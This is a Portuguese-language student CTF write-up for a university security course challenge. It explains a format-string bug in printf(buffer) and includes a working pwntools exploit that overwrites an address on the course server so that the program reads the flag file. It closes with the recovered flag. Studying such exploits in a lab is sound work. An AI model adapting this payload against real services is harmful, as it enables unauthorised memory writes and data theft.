# CTF6

1. Existe algum ficheiro que é aberto e lido pelo programa?

Sim, o programa lê um ficheiro com readtxt

2. Existe alguma forma de controlar o ficheiro que é aberto?

Sim, encontramos o nome ficheiro introduzido pelo user com scanf, rules.txt, e trocamos para flag.txt para que o programa leia a flag

3. Existe alguma format string? Se sim, em que é vulnerável e o que podes fazer?

Sim, existe uma format string na linha printf(buffer); que nos permite mudar a string buffer para uma feita por nós

## Codigo da exploit

```python
#!/usr/bin/python3
from pwn import *
import re  # RegEx

# https://docs.pwntools.com/en/stable/fmtstr.html
# Usamos FmtStr, como definido acima, para obter a payload
def send_payload(payload):
    temp_connection = remote('ctf-fsi.fe.up.pt', 4005)
    temp_connection.sendline(payload)
    response = temp_connection.recvall()
    temp_connection.close()
    return response
    
# Configurar o contexto para a arquitetura correta
context(arch='i386', log_level='debug')

# Configurar a conexão
port = 4005
remote_connection = remote('ctf-fsi.fe.up.pt', port)
res = remote_connection.recvuntil(b"flag:\n")
print(res)
match = re.search(r"hint: ([a-f0-9]{8})", res.decode('utf-8'))
if match:
    target_address = int(match.group(1), 16)
    addr_readtxt = 0x080497a5 #Endereço obtido do readtxt
    flag_name = b'./flag**'

    # Usamos o FmtStr para encontrar a payload
    format_string_helper = FmtStr(send_payload)
    format_offset = format_string_helper.offset

    # Construimos a payload
    payload = flag_name + fmtstr_payload(
        format_offset + len(flag_name) // 4,
        {target_address: addr_readtxt},
        numbwritten=len(flag_name)
    )

    # Enviar a payload para tentar modificar o nome do arquiv
    remote_connection.sendline(payload)
    buf = remote_connection.recvall().decode(errors="backslashreplace")
    print(buf)

remote_connection.close()
```

## Resultado da exploit

![Resultado](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/resCTF6.png)

A flag encontrada foi flag{L34k1ng_Fl4g_0ff_Th3_St4ck_44789C2D}